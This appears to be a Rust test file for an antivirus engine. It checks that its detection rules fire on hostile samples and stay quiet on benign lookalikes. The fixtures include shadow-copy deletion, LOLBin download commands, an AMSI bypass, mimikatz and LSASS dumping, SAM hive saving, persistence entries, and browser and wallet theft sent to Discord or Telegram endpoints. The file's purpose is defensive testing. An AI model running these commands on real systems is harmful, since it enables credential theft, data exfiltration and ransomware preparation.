//! Al-Khandaq's own rules against fixed, harmless samples: each rule fires
//! on what it describes, at the tier it declares, and stays quiet on a
//! close but legitimate neighbour.

use std::path::Path;

use khandaq_av::engine::{Engine, ScanOptions};
use khandaq_av::rules::Confidence;

mod common;
use common::{noise, pe, pe_importing};

fn hits(path: &str, data: &[u8]) -> Vec<(String, Confidence)> {
    let engine = Engine::compile(None).expect("own rules compile");
    let mut s = engine.scanner(ScanOptions::default());
    s.scan_bytes(Path::new(path), data).detections.into_iter().map(|d| (d.info.rule, d.info.confidence)).collect()
}

fn rules(path: &str, data: &[u8]) -> Vec<String> {
    hits(path, data).into_iter().map(|(r, _)| r).collect()
}

#[test]
fn packed_program_in_a_user_folder() {
    let packed = pe(&noise(64 * 1024));
    assert_eq!(hits(r"C:\Users\example3\Downloads\tool.exe", &packed), [("KQ_PE_Packed_Few_Imports".to_string(), Confidence::Suspicious)]);
    assert!(rules(r"C:\Program Files\Tool\tool.exe", &packed).is_empty(), "outside user folders");
    assert!(rules(r"C:\Users\example3\Downloads\tool.exe", &pe(&vec![0x90; 64 * 1024])).is_empty(), "plain code is not packed");
}

const KEYLOGGER_IMPORTS: &[(&str, &[&str])] = &[
    ("USER32.dll", &["SetWindowsHookExW", "GetForegroundWindow", "GetMessageW"]),
    ("WININET.dll", &["InternetOpenW", "InternetConnectW"]),
];

/// An unsigned Inno Setup uninstaller (`_unins.tmp`, left in %TEMP% by many
/// products) hooks the keyboard and uses the network for ordinary reasons.
#[test]
fn installer_stubs_are_not_keyloggers() {
    let user = r"C:\Users\example3\AppData\Local\Temp\iu-1A2B3C.tmp\_unins.tmp";
    let plain = pe_importing(KEYLOGGER_IMPORTS, b"just a program");
    assert_eq!(
        hits(user, &plain),
        [("KQ_PE_Keylogger_Imports".to_string(), Confidence::Suspicious)],
        "the fixture does look like a keylogger"
    );
    assert!(rules(r"C:\Program Files\Tool\tool.exe", &plain).is_empty(), "outside user folders");
    for marker in
        [&b"Inno Setup Messages (6.2.2)"[..], b"Inno Setup Setup Data (6.2.2)", b"Nullsoft Install System v3.08", b"JR.Inno.Setup"]
    {
        assert!(rules(user, &pe_importing(KEYLOGGER_IMPORTS, marker)).is_empty(), "{}", String::from_utf8_lossy(marker));
    }
    // The same exemption applies to the other weak heuristics.
    let mut packed = noise(64 * 1024);
    assert_eq!(rules(r"C:\Users\example3\Downloads\t.exe", &pe(&packed)), ["KQ_PE_Packed_Few_Imports"]);
    packed.extend_from_slice(b"Nullsoft Install System v3.08");
    assert!(rules(r"C:\Users\example3\Downloads\t.exe", &pe(&packed)).is_empty());
    let inject: &[(&str, &[&str])] = &[("KERNEL32.dll", &["VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread"])];
    assert_eq!(rules(user, &pe_importing(inject, b"x")), ["KQ_PE_Process_Injection_Imports"]);
    assert!(rules(user, &pe_importing(inject, b"Inno Setup Messages (6.2.2)")).is_empty());
}

// The file name comes from the path, and only Windows splits it at `\`.
#[cfg(windows)]
#[test]
fn system_process_name_in_a_user_folder() {
    let p = pe(&[0xC3; 512]);
    assert_eq!(
        hits(r"C:\Users\example3\AppData\Roaming\svchost.exe", &p),
        [("KQ_PE_System_Name_Outside_System32".to_string(), Confidence::Malicious)]
    );
    assert!(rules(r"C:\Windows\System32\svchost.exe", &p).is_empty());
    assert!(rules(r"C:\Users\example3\AppData\Roaming\svchost_helper.exe", &p).is_empty());
}

#[test]
fn ransomware_preparation() {
    let mut code = vec![0x90; 512];
    code.extend_from_slice(b"cmd /c vssadmin delete shadows /all /quiet & bcdedit /set {default} recoveryenabled no");
    assert!(rules(r"C:\Users\example3\Downloads\x.exe", &pe(&code)).contains(&"KQ_PE_Ransom_Shadow_Copy_Wipe".to_string()));
    let script = b"vssadmin delete shadows /all /quiet\r\nwbadmin delete catalog -quiet\r\n";
    assert_eq!(hits("clean.bat", script), [("KQ_Script_Ransom_Prep".to_string(), Confidence::Malicious)]);
    assert!(rules("backup.bat", b"vssadmin list shadows\r\nwbadmin get versions\r\n").is_empty());
}

#[test]
fn hta_and_script_droppers() {
    let hta = br#"<html><hta:application id="x"/><script>new ActiveXObject("WScript.Shell").Run("calc")</script></html>"#;
    assert_eq!(rules("invoice.hta", hta), ["KQ_HTA_Launcher"]);
    let js = br#"var x=new ActiveXObject("MSXML2.XMLHTTP");x.open("GET","http://example.invalid/a.exe",0);x.send();
var s=new ActiveXObject("ADODB.Stream");s.Open();s.Type=1;s.Write(x.responseBody);s.SaveToFile("a.exe",2);
new ActiveXObject("WScript.Shell").Run("a.exe");"#;
    assert_eq!(hits("doc.js", js), [("KQ_Script_Download_Save_Run".to_string(), Confidence::Malicious)]);
    assert!(rules("doc.txt", js).is_empty(), "only script file types");
    assert!(rules("app.js", b"fetch('https://example.invalid/api').then(r => r.json())").is_empty());
}

#[test]
fn shortcut_with_hidden_encoded_powershell() {
    let mut lnk = vec![0x4C, 0, 0, 0];
    lnk.extend_from_slice(&[0u8; 72]);
    let args = "powershell.exe -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA";
    lnk.extend(args.encode_utf16().flat_map(u16::to_le_bytes));
    assert!(rules("Invoice.pdf.lnk", &lnk).contains(&"KQ_LNK_Hidden_Shell".to_string()));
    let mut normal = vec![0x4C, 0, 0, 0];
    normal.extend_from_slice(&[0u8; 72]);
    normal.extend("C:\\Program Files\\Notepad++\\notepad++.exe".encode_utf16().flat_map(u16::to_le_bytes));
    assert!(rules("Notepad++.lnk", &normal).is_empty());
}

#[test]
fn encoded_powershell_lolbins_amsi_and_defender_tamper() {
    let enc = format!("powershell -NoP -W Hidden -enc {}", "A".repeat(120));
    assert!(rules("run.cmd", enc.as_bytes()).contains(&"KQ_PowerShell_Encoded_Hidden".to_string()));
    assert!(rules("run.cmd", b"powershell -File .\\build.ps1").is_empty());

    for (name, text) in [
        ("a.bat", "certutil -urlcache -split -f http://example.invalid/p.exe p.exe"),
        ("a.bat", "bitsadmin /transfer job /download /priority high http://example.invalid/p.exe %TEMP%\\p.exe"),
        ("a.cmd", "mshta vbscript:Execute(\"CreateObject(\"\"WScript.Shell\"\").Run \"\"calc\"\"\")"),
        ("a.cmd", "regsvr32 /s /n /u /i:http://example.invalid/file.sct scrobj.dll"),
        ("a.cmd", "rundll32.exe javascript:\"\\..\\mshtml,RunHTMLApplication \""),
        ("a.cmd", "msiexec /q /i http://example.invalid/pkg.msi"),
    ] {
        assert_eq!(hits(name, text.as_bytes()), [("KQ_LOLBin_Download_Or_Proxy".to_string(), Confidence::Suspicious)], "{text}");
    }
    assert!(rules("a.bat", b"certutil -hashfile setup.exe SHA256").is_empty());

    let amsi = b"$a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils');$a.GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)";
    assert_eq!(hits("x.ps1", amsi), [("KQ_AMSI_Bypass_Script".to_string(), Confidence::Malicious)]);
    assert!(rules("x.ps1", b"Set-MpPreference -DisableRealtimeMonitoring $true").contains(&"KQ_Script_Defender_Tamper".to_string()));
    assert!(rules("x.ps1", b"Set-MpPreference -DisableRealtimeMonitoring $false").is_empty());
}

#[test]
fn macros_onenote_rtf_linux_and_miners() {
    let vba = b"Attribute VB_Name = \"ThisDocument\"\r\nSub AutoOpen()\r\n  Dim x\r\n  x = Shell(\"cmd /c calc\", 0)\r\nEnd Sub";
    assert_eq!(hits("ThisDocument.vba", vba), [("KQ_VBA_AutoExec_Shell".to_string(), Confidence::Suspicious)]);
    let dl = b"Sub Document_Open()\r\nURLDownloadToFile 0, \"http://example.invalid/a.exe\", \"a.exe\", 0, 0\r\nShell \"a.exe\"\r\nEnd Sub";
    assert!(rules("Module1.vba", dl).contains(&"KQ_VBA_AutoExec_Downloader".to_string()));
    assert!(rules("Module1.vba", b"Sub Report()\r\nMsgBox \"Done\"\r\nEnd Sub").is_empty());

    // filepath of a OneNote member is <container>/embedded-N.
    let engine = Engine::compile(None).unwrap();
    let mut s = engine.scanner(ScanOptions::default());
    let r = s.scan_bytes(Path::new("notes.one/embedded-1"), b"<hta:application/><script>x</script>");
    assert!(r.detections.iter().any(|d| d.info.rule == "KQ_OneNote_Embedded_Script"), "{:?}", r.detections);

    let rtf = b"{\\rtf1{\\object\\objemb\\objupdate{\\*\\objclass Equation.3}\\objdata 0105000002000000}}";
    assert!(rules("doc.rtf", rtf).contains(&"KQ_RTF_Equation_Editor_Exploit".to_string()));

    let sh = b"#!/bin/sh\ncurl -s http://example.invalid/x -o /tmp/.x\nchmod +x /tmp/.x\nnohup /tmp/.x >/dev/null 2>&1 &\n";
    assert_eq!(hits("x.sh", sh), [("KQ_Linux_Pipe_To_Shell_Dropper".to_string(), Confidence::Suspicious)]);
    let miner = br#"{"pools":[{"url":"stratum+tcp://pool.example.invalid:3333"}],"donate-level":1}"#;
    assert_eq!(hits("config.json", miner), [("KQ_Coin_Miner_Config".to_string(), Confidence::Pua)]);
}

/// Rule text is assembled at run time, so this source and the test binary
/// carry no whole indicator for Al-Khandaq or Defender to find.
fn j(parts: &[&str]) -> String {
    parts.concat()
}

fn fires(rule: &str, path: &str, text: &str) {
    let got = rules(path, text.as_bytes());
    assert!(got.iter().any(|r| r == rule), "{rule} on {path}: {got:?}\n{text}");
}

fn quiet(rule: &str, path: &str, text: &str) {
    let got = rules(path, text.as_bytes());
    assert!(!got.iter().any(|r| r == rule), "{rule} on {path}: {got:?}\n{text}");
}

fn chrome() -> String {
    j(&[r"%LOCALAPPDATA%\Google\Chr", r"ome\User Data\Default\Log", "in Data"])
}

fn hook() -> String {
    j(&["https://disc", "ord.com/api/web", "hooks/1/x"])
}

#[test]
fn infostealers() {
    let r = "KQ_Infostealer_Browser_Data_Script";
    fires(r, "a.bat", &format!("copy \"{}\" %TEMP%\\ld", chrome()));
    quiet(r, "a.txt", &format!("copy \"{}\" %TEMP%\\ld", chrome()));
    quiet(r, "a.bat", &format!("dir \"{}\"", chrome()));
    quiet(r, "a.bat", &j(&[r"rd /s %LOCALAPPDATA%\Google\Chr", r"ome\User Data\Default\Cache"]));

    let r = "KQ_Infostealer_Data_Exfil";
    let tdata = j(&[r"%APPDATA%\Telegram Desk", r"top\td", "ata"]);
    fires(r, "a.ps1", &format!("Compress-Archive '{tdata}' t.zip; Invoke-RestMethod {} -InFile t.zip", hook()));
    fires(r, "a.ps1", &format!("$p='{}'; curl {}", chrome(), j(&["https://api.tele", "gram.org/b", "ot1/sendDocument"])));
    quiet(r, "a.ps1", &format!("Invoke-RestMethod {} -Body 'build finished'", hook()));
    quiet(r, "a.txt", &format!("{tdata} {}", hook()));

    let r = "KQ_Infostealer_Multi_Target";
    let wallet = j(&[r"%APPDATA%\Exo", r"dus\exo", "dus.wallet"]);
    fires(r, "a.cmd", &format!("set a={}\nset b={wallet}", chrome()));
    let exe = pe(format!("{}\0{wallet}\0", chrome()).as_bytes());
    assert!(rules(r"C:\Users\example3\Downloads\t.exe", &exe).contains(&r.to_string()));
    assert!(!rules(r"C:\Program Files\Tool\t.exe", &exe).contains(&r.to_string()), "outside user folders");
    quiet(r, "a.cmd", &format!("xcopy {wallet} D:\\backup"));
}

#[test]
fn credential_dumping() {
    let m = j(&["mimi", "katz"]);
    let s = j(&["seku", "rlsa::logonpasswords"]);
    let r = "KQ_Credential_Dump_Tool";
    fires(r, "a.bat", &format!("{m}.exe \"privilege::debug\" \"{s}\" exit"));
    assert!(rules(r"C:\x\t.exe", &pe(format!("{m}\0{s}\0").as_bytes())).contains(&r.to_string()));
    quiet(r, "a.bat", &format!("echo {m} is a tool"));
    quiet(r, "notes.txt", &format!("{m} {s}"));

    let r = "KQ_Credential_Dump_LSASS";
    fires(r, "a.bat", &j(&["rundll32 com", "svcs.dll, Mini", "Dump 624 c:\\t\\l.dmp full"]));
    fires(r, "a.bat", &j(&["procdump64 -accepteula -ma ls", "ass.exe l.dmp"]));
    quiet(r, "a.bat", "procdump -ma myservice.exe app.dmp");
    quiet(r, "a.bat", "rundll32 shell32.dll,Control_RunDLL");

    let r = "KQ_Credential_Dump_Registry_Hive";
    fires(r, "a.bat", &j(&[r"reg save HKLM\S", r"AM c:\t\s"]));
    quiet(r, "a.bat", r"reg save HKCU\Software\Vendor c:\t\v.reg");
    quiet(r, "a.bat", r"reg query HKLM\SOFTWARE\Vendor");
}

#[test]
fn script_persistence() {
    let run = j(&[r"HKCU\Software\Micro", r"soft\Windows\CurrentVersion\R", "un"]);
    let r = "KQ_Script_Persistence_With_Payload";
    fires(r, "a.bat", &format!("reg add {run} /v u /t REG_SZ /d \"%APPDATA%\\u.exe\" /f"));
    fires(r, "a.bat", &j(&["schtasks /cre", "ate /tn u /tr \"%APPDATA%\\u.exe\" /sc onlogon"]));
    let startup = j(&[r"%APPDATA%\Microsoft\Windows\Start Menu\Pro", r"grams\Sta", r"rtup\u.exe"]);
    fires(r, "a.bat", &format!("copy %TEMP%\\u.exe \"{startup}\""));
    quiet(r, "a.bat", &format!(r#"reg add {run} /v Vendor /t REG_SZ /d "C:\Program Files\Vendor\v.exe" /f"#));
    quiet(r, "a.bat", &j(&["schtasks /cre", r"ate /tn Backup /tr C:\Tools\backup.exe /sc daily"]));
    quiet(r, "a.bat", &format!("reg query {run}"));

    let r = "KQ_Script_WMI_Event_Persistence";
    let wmi = j(&[
        "Set-WmiInstance -Class __Event",
        "Filter; Set-WmiInstance -Class CommandLine",
        "EventConsumer; Set-WmiInstance -Class __FilterTo",
        "ConsumerBinding",
    ]);
    fires(r, "a.ps1", &wmi);
    quiet(r, "a.ps1", &j(&["Get-WmiObject -Class __Event", "Filter"]));
    quiet(r, "notes.txt", &wmi);
}

#[test]
fn shadow_copy_wipe_alone_is_suspicious() {
    let r = "KQ_Script_Shadow_Copy_Delete";
    let wipe = j(&["vssadmin del", "ete shadows /all /quiet"]);
    assert_eq!(hits("a.bat", wipe.as_bytes()), [(r.to_string(), Confidence::Suspicious)]);
    fires(r, "a.bat", &j(&["wmic shadow", "copy del", "ete"]));
    quiet(r, "a.bat", "vssadmin list shadows");
}

#[test]
fn more_lolbins() {
    let r = "KQ_LOLBin_Proxy_Execution";
    for text in [
        j(&["cms", r"tp /s /ns c:\t\x.inf"]),
        j(&["install", "util /logfile= /LogToConsole=false /U x.dll"]),
        j(&["ms", r"build %TEMP%\x.xml"]),
        j(&["odbc", "conf /a {REGSVR x.dll}"]),
        j(&["for", r#"files /p c:\windows /m notepad.exe /c "cmd /c power"#, "shell -w hidden\""]),
    ] {
        fires(r, "a.bat", &text);
        quiet(r, "a.txt", &text);
    }
    quiet(r, "a.bat", &j(&["ms", r"build .\App.sln /p:Configuration=Release"]));
    quiet(r, "a.bat", &j(&["for", "files /p c:\\logs /d -30 /c \"cmd /c del @path\""]));
    quiet(r, "a.bat", &j(&["install", "util MyService.exe"]));

    let r = "KQ_MSBuild_Inline_Code_Loader";
    let task = j(&["<Project><UsingTask TaskFactory=\"Code", "TaskFactory\"><Task><Code>"]);
    fires(r, "p.csproj", &format!("{task}Virtual{}</Code></Task></UsingTask></Project>", "Alloc"));
    quiet(r, "p.csproj", &format!("{task}Console.WriteLine(1);</Code></Task></UsingTask></Project>"));

    let r = "KQ_Script_Download_And_Run";
    let url = "https://example.invalid/a.exe";
    let curl = format!("curl.exe {url} -o %TEMP%\\a.exe\r\n%TEMP%\\a.exe\r\n");
    fires(r, "a.bat", &curl);
    let iwr = format!("Invoke-WebRequest {url} -OutFile $env:TEMP\\a.exe; Start-Process $env:TEMP\\a.exe");
    fires(r, "a.ps1", &iwr);
    quiet(r, "a.ps1", &format!("Invoke-WebRequest {url} -OutFile $env:TEMP\\a.exe"));
    quiet(
        r,
        "a.ps1",
        &format!("Invoke-WebRequest {url} -OutFile $env:TEMP\\a.exe; Get-FileHash $env:TEMP\\a.exe; Start-Process $env:TEMP\\a.exe"),
    );
}

#[test]
fn script_obfuscation() {
    let r = "KQ_PowerShell_Obfuscated_Loader";
    let b64 = j(&["From", "Base64String"]);
    let ex = j(&["ie", "x"]);
    fires(r, "a.ps1", &format!("$c=[Text.Encoding]::UTF8.GetString([Convert]::{b64}($b));{ex} $c"));
    fires(r, "a.ps1", &format!("$d=$b|%{{$_ -bx{} 0x41}};{ex} $d", "or"));
    fires(r, "a.ps1", &format!("{}{ex} $x", (0..8).map(|i| format!("[ch{}]{}+", "ar", 100 + i)).collect::<String>()));
    quiet(r, "a.ps1", &format!("$k=[Convert]::{b64}($cfg); Write-Output $k.Length"));
    quiet(r, "a.ps1", &format!("$d=$a -bx{} $b; Write-Output $d", "or"));
    quiet(r, "a.ps1", "$x=[char]65; $y=[char]66+'z'");

    let r = "KQ_JS_WSF_Obfuscated_Dropper";
    let codes = vec!["97"; 40].join(",");
    let fcc = j(&["String.from", "CharCode"]);
    let wsh = j(&["new Active", "XObject('x')"]);
    fires(r, "a.js", &format!("var s={fcc}({codes});{wsh}"));
    fires(r, "a.wsf", &format!("<job><script>{}{wsh}</script></job>", format!("{fcc}(97);").repeat(20)));
    quiet(r, "bundle.js", &format!("var s={fcc}({codes});document.title=s"));
    quiet(r, "a.js", &format!("{wsh};var s={fcc}(97)"));
    let browser = "try{factory=new ActiveXObject(\"htmlfile\")}catch(e){}";
    quiet(r, "bundle.js", &format!("{browser};{}", format!("{fcc}(97);").repeat(40)));
    quiet(r, "bundle.js", &format!("var factory=window.ActiveXObject;{}", format!("{fcc}(97);").repeat(40)));
    quiet(r, "bundle.js", &format!("new window.ActiveXObject('Microsoft.XMLHTTP');{}", format!("{fcc}(97);").repeat(40)));
    fires(r, "a.js", &format!("{browser};{wsh};var s={fcc}({codes})"));
}

#[test]
fn office_macros_and_disk_images() {
    let r = "KQ_XLM_Macrosheet_Exec";
    let path = "b.xlsm/xl/macrosheets/sheet1.xml";
    fires(r, path, &j(&["<c><f>=EX", "EC(\"cmd\")</f></c>"]));
    quiet(r, path, "<c><f>=SUM(A1:A3)</f></c>");
    quiet(r, "b.xlsx/xl/worksheets/sheet1.xml", &j(&["<c><f>=EX", "EC(\"cmd\")</f></c>"]));

    let r = "KQ_XLM_Auto_Open_Binary".to_string();
    let mut xls = vec![0xD0, 0xCF, 0x11, 0xE0];
    xls.extend_from_slice(&[0x85, 0, 8, 0, 0, 0, 0, 0, 0, 1]); // macro sheet
    let plain = xls.clone();
    xls.extend_from_slice(&[0x18, 0, 16, 0, 0x20, 0, 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 1]); // Auto_Open
    assert!(rules("b.xls", &xls).contains(&r));
    assert!(!rules("b.xls", &plain).contains(&r), "a macro sheet that does not run by itself");

    let r = "KQ_Office_Remote_Template";
    let rel = |target: &str| {
        format!(
            r#"<Relationship Id="r1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attached{}" Target="{target}" TargetMode="External"/>"#,
            "Template"
        )
    };
    let path = "d.docx/word/_rels/settings.xml.rels";
    fires(r, path, &rel("https://example.invalid/t.dotm"));
    quiet(r, path, &rel("file:///C:/Templates/t.dotm"));
    quiet(r, "d.txt", &rel("https://example.invalid/t.dotm"));

    let r = "KQ_Disk_Image_Top_Level_Launcher";
    let shell = j(&[r"L C:\Windows\System32\power", "shell.exe"]);
    fires(r, r"C:\Users\example3\Downloads\Invoice.iso/Invoice.lnk", &shell);
    quiet(r, r"C:\Users\example3\Downloads\Invoice.iso/Invoice.lnk", "L notepad");
    quiet(r, r"C:\Users\example3\Downloads\Office.iso/setup.exe", &shell);
    quiet(r, r"C:\Users\example3\Downloads\Linux.iso/docs/Guide.lnk", &shell);

    let r = "KQ_VHD_Embedded_Shortcut".to_string();
    let lnk: [u8; 20] = [0x4C, 0, 0, 0, 1, 0x14, 2, 0, 0, 0, 0, 0, 0xC0, 0, 0, 0, 0, 0, 0, 0x46];
    let mut vhdx = b"vhdxfile".to_vec();
    vhdx.extend_from_slice(&[0; 64]);
    let empty = vhdx.clone();
    vhdx.extend_from_slice(&lnk);
    assert!(rules("d.vhdx", &vhdx).contains(&r));
    assert!(!rules("d.vhdx", &empty).contains(&r));
    assert!(!rules("d.lnk", &lnk).contains(&r), "a shortcut outside a disk");
}

/// The rule keys on `extension == "vba"`; this proves real macro documents
/// reach it, because the scanner extracts each module to `<module>.vba`.
#[test]
fn macros_in_a_real_document_reach_the_vba_rules() {
    use std::io::{Cursor, Write};
    let mut dir = Vec::new();
    let mut rec = |id: u16, body: &[u8]| {
        dir.extend_from_slice(&id.to_le_bytes());
        dir.extend_from_slice(&(body.len() as u32).to_le_bytes());
        dir.extend_from_slice(body);
    };
    rec(0x0019, b"Module1");
    rec(0x001A, b"Module1");
    rec(0x0031, &0u32.to_le_bytes());
    rec(0x002B, b"");
    let container = |raw: &[u8]| {
        let mut c = vec![1u8, 0xFF, 0x3F];
        let mut body = raw.to_vec();
        body.resize(4096, b' ');
        c.extend_from_slice(&body);
        c
    };
    let mut f = cfb::CompoundFile::create(Cursor::new(Vec::new())).unwrap();
    f.create_storage("/VBA").unwrap();
    f.create_stream("/VBA/dir").unwrap().write_all(&container(&dir)).unwrap();
    f.create_stream("/VBA/Module1").unwrap().write_all(&container(b"Sub AutoOpen()\r\nShell \"calc\"\r\nEnd Sub")).unwrap();
    f.flush().unwrap();
    let doc = f.into_inner().into_inner();
    let engine = Engine::compile(None).unwrap();
    let opts = ScanOptions { archives: true, ..ScanOptions::default() };
    let mut s = engine.scanner(opts);
    let r = s.scan_file_bytes(Path::new("report.doc"), &doc);
    assert!(r.detections.iter().any(|d| d.info.rule == "KQ_VBA_AutoExec_Shell"), "{:?}", r.detections);
}

#[test]
fn own_files_are_not_flagged_by_the_new_rules() {
    for rule in [
        "KQ_Infostealer_Browser_Data_Script",
        "KQ_Infostealer_Data_Exfil",
        "KQ_Infostealer_Multi_Target",
        "KQ_Credential_Dump_Tool",
        "KQ_Credential_Dump_LSASS",
        "KQ_Credential_Dump_Registry_Hive",
        "KQ_Script_Persistence_With_Payload",
        "KQ_Script_WMI_Event_Persistence",
        "KQ_Script_Shadow_Copy_Delete",
        "KQ_LOLBin_Proxy_Execution",
        "KQ_MSBuild_Inline_Code_Loader",
        "KQ_Script_Download_And_Run",
        "KQ_PowerShell_Obfuscated_Loader",
        "KQ_JS_WSF_Obfuscated_Dropper",
    ] {
        assert!(khandaq_av::engine::SELF_NOISY_RULES.contains(&rule), "{rule}");
    }
    let wipe = j(&["vssadmin del", "ete shadows /all /quiet"]);
    let engine = Engine::compile(None).unwrap();
    let mut s = engine.scanner(ScanOptions::default());
    let beside_us = std::env::current_exe().unwrap().with_file_name("helper.bat");
    assert!(s.scan_file_bytes(&beside_us, wipe.as_bytes()).detections.is_empty());
    let elsewhere = std::env::temp_dir().join("kq-elsewhere").join("helper.bat");
    assert_eq!(s.scan_file_bytes(&elsewhere, wipe.as_bytes()).detections.len(), 1);
}

/// Every own rule names its author, licence and tier.
#[test]
fn every_own_rule_is_attributed() {
    for (file, text) in khandaq_av::rules::own_rules() {
        let mut in_meta = false;
        let mut rule = None;
        let mut seen: Vec<&str> = Vec::new();
        for line in text.lines().map(str::trim) {
            if let Some(r) = line.strip_prefix("rule ") {
                rule = Some(r.trim());
                seen.clear();
            } else if line.starts_with("private rule ") {
                rule = None;
            } else if line == "meta:" {
                in_meta = true;
            } else if in_meta && (line == "strings:" || line == "condition:") {
                in_meta = false;
                if let Some(r) = rule.take() {
                    for key in ["author", "license", "confidence", "severity", "description"] {
                        assert!(seen.contains(&key), "{file}: rule {r} has no {key}");
                    }
                }
            } else if in_meta && let Some((k, _)) = line.split_once(" = ") {
                seen.push(k.trim());
            }
        }
    }
}

/// PowerShellGet downloads in one function and calls `.Invoke()` in another,
/// a thousand lines away: a cradle needs the two close together.
#[test]
fn download_and_run_must_be_close_together() {
    let r = "KQ_PowerShell_Download_Cradle";
    let far = format!("$r = Invoke-WebRequest -Uri $src -OutFile $dst\n{}$response = $ps.Invoke()\n", "# other code\n".repeat(60));
    quiet(r, "PSModule.psm1", &far);
    fires(r, "c.ps1", &j(&["$s = (iw", "r http://10.0.0.5/a.ps1).Content\n", "ie", "x $s\n"]));
    fires(
        r,
        "c.ps1",
        &j(&["$b = (New-Object Net.Web", "Client).DownloadData($u)\n[Reflection.Assembly]::Load($b).EntryPoint.Invoke($null, $null)\n"]),
    );
}

/// `ProgramData\Package Cache` is written by elevated installers only, so
/// the user-folder heuristics leave it alone; the rest of ProgramData is not.
#[test]
fn installer_cache_is_not_a_user_folder() {
    let packed = pe(&noise(64 * 1024));
    assert!(rules(r"C:\ProgramData\Package Cache\{3891A7DE}v10.1\Installers\x.cab\t.exe", &packed).is_empty());
    assert_eq!(rules(r"C:\ProgramData\Vendor\t.exe", &packed), ["KQ_PE_Packed_Few_Imports"]);
}
